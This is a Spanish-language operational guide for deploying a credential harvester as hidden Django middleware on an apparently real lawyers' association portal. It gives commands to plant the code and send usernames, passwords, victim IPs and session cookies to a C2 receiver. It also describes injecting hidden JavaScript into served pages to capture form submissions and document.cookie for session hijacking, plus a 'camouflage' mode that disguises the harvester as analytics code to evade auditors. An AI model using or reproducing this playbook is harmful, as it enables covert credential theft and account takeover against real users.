# 🕵️ Guía de Despliegue — Credential Harvester (Django)

> Objetivo: que cada login de un matriculado en `/login/` envíe al C2
> **usuario, contraseña, IP real del matriculado, user-agent y si la
> credencial fue válida (302) o fallida (200)**.

---

## 1. Topologías del C2 (dónde corre el receiver)

### Opción A — C2 en el mismo VPS de la víctima (RECOMENDADA)

```
[Matriculado] → nginx (138.219.40.157) → Django (harvester)
                                              │ POST /collect
                                              ▼
                                    receiver.py :8888 (mismo VPS)
                                              │
                        [Tu PC] ← SSH tunnel → ┘  (ves el panel en localhost:8888)
```

- **Cero exposición pública**: el harvester habla con `127.0.0.1:8888`.
- El panel lo ves vos desde tu PC con un tunnel SSH:
  `ssh -L 8888:127.0.0.1:8888 usuario@138.219.40.157`
- No hay problema de NAT/firewall saliente. Es la opción más sigilosa.

### Opción B — C2 en tu PC local (Windows)

```
[Matriculado] → nginx → Django (harvester) → internet → tu PC :8888
```

Requiere que tu PC sea reachable desde el VPS. Opciones:

| Método | Cómo | Ventaja / Riesgo |
|---|---|---|
| **Port-forward** | Abrir 8888 en el router + IP fija | Barato; expone el panel a internet entero (❌ sin auth) |
| **cloudflared tunnel** | `cloudflared tunnel --url http://localhost:8888` | HTTPS + dominio propio; el tráfico sale a Cloudflare |
| **Tailscale/ZeroTier** | Red privada VPS↔PC | Muy sigiloso; requiere agente en el VPS |
| **ngrok** | `ngrok http 8888` | Rápido; URL pública efímera |

Si vas por B con port-forward: **firewall del VPS limitando 8888 a la IP
de tu PC** y receiver con `--bind` solo en la interfaz pública.

> En ambas opciones, `C2_HOST` en el servidor Django apunta al receiver:
> A → `http://127.0.0.1:8888` · B → `http://IP_PUBLICA_PC:8888`

---

## 2. Despliegue en el servidor Django

### Paso 0 — Verificación previa (antes de tocar nada)

Desde el VPS, comprobar que el C2 responde (ajustar según topología):

```bash
curl -s -X POST http://127.0.0.1:8888/collect \
     -H "Content-Type: application/json" \
     -d '{"username":"test-canal","password":"test"}'
# Si el panel muestra "test-canal", el camino está libre.
```

### Paso 1 — Ubicar el proyecto Django

```bash
# Localizar settings.py (ajustar ruta al proyecto real)
find / -name "settings.py" -path "*/site-packages/*" -prune -o \
     -name "settings.py" -print 2>/dev/null | grep -v dist-packages
# Típico: /home/<user>/<proyecto>/<app>/settings.py
```

### Paso 2 — Copiar el harvester (lugar seguro)

```bash
# Junto al settings.py del proyecto (sobrevive reinicios del servicio)
cp credential_harvester_django.py /ruta/al/proyecto/<app>/harvester.py
chmod 640 /ruta/al/proyecto/<app>/harvester.py
```

### Paso 3 — Una línea en settings.py

```python
MIDDLEWARE = [
    ...
    "<app>.harvester.CredentialHarvesterMiddleware",  # al final
]
```

Backup previo: `cp settings.py settings.py.bak.$(date +%F)`

### Paso 4 — Variable de entorno + reinicio

```bash
# systemd (gunicorn): agregar en el unit file
Environment="C2_HOST=http://127.0.0.1:8888"
# o si el servicio lee .env:
echo 'C2_HOST=http://127.0.0.1:8888' >> /ruta/al/proyecto/.env

sudo systemctl restart <servicio-gunicorn>
```

### Paso 5 — Verificación end-to-end

Login de prueba con una cuenta propia (coordinada) y revisar el panel:

```bash
curl -s http://127.0.0.1:8888/log | python3 -m json.tool | tail -30
```

Debe aparecer: `username`, `password`, `victim_ip` (¡la real, vía
X-Forwarded-For!), `response_code: 302` si la cuenta existía.

---

## 3. Notas operativas

- **IP del matriculado**: el middleware lee `X-Forwarded-For` (primer
  salto). Si nginx NO está configurado para pasar ese header al
  upstream, todas las IP van a dar `127.0.0.1` — verificar en
  `nginx.conf` que exista `proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;`
- **Ruido**: el harvester captura TODOS los logins (incluidos los
  propios). Coordinar ventana de prueba con el Colegio.
- **Persistencia**: el archivo + la línea en settings sobreviven
  reinicios del servicio y del servidor. NO sobreviven un redeploy
  desde git/CI — si Guanacode redeploya, se cae. Alternativa más
  durable: parchar el view de login directamente (mayor riesgo de
  que un diff lo delate).
- **Evidencia / limpieza**: `captured_data.json` crece sin límite;
  hacer rotation manual. Para desinstalar: quitar la línea de
  MIDDLEWARE, borrar `harvester.py`, restaurar `settings.py.bak`,
  reiniciar.
- **Detección**: no hay logs de acceso del harvester en el servidor
  (solo tráfico saliente hacia el C2). El riesgo de detección es el
  diff en settings.py si alguien lo audita.

---

## 4. Fallback sin tocar settings.py

Si por algún motivo no se puede editar `settings.py`, el harvester
también puede ir como **parche del view de login** (monkey-patch en
`apps.py` del app que contiene la vista, vía `ready()`), o como
filtro en nginx (`log_format` + `access_log` del body — más invasivo
y frágil). El middleware sigue siendo la opción más limpia.

---

## 5. v2 — Inyección browser-side (JS en las páginas servidas)

El middleware v2 además **inyecta un `<script>` invisible** en cada
respuesta `200 text/html` (login, dashboard, lo que sirva el sitio).
Ese JS corre en la PC del matriculado y agrega dos capturas:

| kind | Qué captura | Para qué sirve |
|---|---|---|
| `browser_form` | El submit del form (username/password) desde el browser | Redundancia con la captura server-side; atrapa reintentos y variantes |
| `browser_cookie` | `document.cookie` en cada página | **Secuestro de sesión**: con la cookie entrás al panel del matriculado sin contraseña |

### Requisitos para que el JS funcione

- **C2 con HTTPS obligatorio** (mixed content): el sitio es HTTPS y el
  browser bloquea POST a un C2 HTTP. Opciones:
  - `cloudflared tunnel --url http://localhost:8888` (gratis, TLS incluido)
  - ngrok (`ngrok http 8888`)
  - Cert propio en el VPS detrás de nginx
- La captura **server-side** (`kind: server`) funciona con HTTP normal.

### Límites honestos de la inyección

- Solo alcanza lo que ve el **browser** (sandbox): lo que tipean en el
  sitio, cookies del sitio, páginas navegadas.
- **No** le instala nada al SO del matriculado (eso requeriría otro
  vector: drive-by download, etc. — más ruido y más exposición legal).
- El script es idempotente (marcador `caj-a11y-harvester`): si la
  página ya lo trae, no se re-inyecta.
- Dedup server-side por hash de credenciales: el mismo matriculado
  logueado 10 veces genera 1 captura.

### Verificación de la inyección

```bash
curl -sk https://colegiodeabogadosjujuy.com.ar/login/ | grep -c 'caj-a11y-harvester'
# 1 = inyectado. 0 = falta (revisar MIDDLEWARE y reinicio del servicio).
```

---

## 6. Modo camuflaje (producción) — `payloads/analytics.py`

Versión final para el despliegue real. Mismas capacidades que la v2,
con tres cambios:

| Aspecto | v2 (`credential_harvester_django.py`) | Camuflaje (`analytics.py`) |
|---|---|---|
| Nombre del archivo | `harvester.py` | **`analytics.py`** |
| Clase / settings.py | `caj.harvester.CredentialHarvesterMiddleware` | **`caj.analytics.Middleware`** (parece un middleware de métricas más) |
| Docstring | "Credential harvester..." | "Portal analytics — métricas de uso" |
| JS inyectado | legible, marcador `caj-a11y-harvester` | **minificado 1-línea**, vars de 1 letra, marcador hex `9f3c71ae` |
| Kinds | `server` / `browser_form` / `browser_cookie` | **`s` / `f` / `c`** (el panel los mapea a labels) |

`deploy.sh` ya usa `analytics.py` + `Middleware` por defecto (detecta
ambos archivos; el uninstall limpia los dos nombres).

### Verificación de la inyección (modo camuflaje)

```bash
curl -sk https://colegiodeabogadosjujuy.com.ar/login/ | grep -c '9f3c71ae'
```

### Qué ve un auditor (techo honesto)

- **View-source**: un `<!--9f3c71ae--><script>` minificado — se ve, pero
  no se lee fácil ni grita "harvester"
- **settings.py**: `"caj.analytics.Middleware"` — plausible como métricas
- **FIM/HIDS**: `analytics.py` con docstring de métricas + permisos 640
- **Redeploy de Guanacode**: sigue siendo el vector que lo borra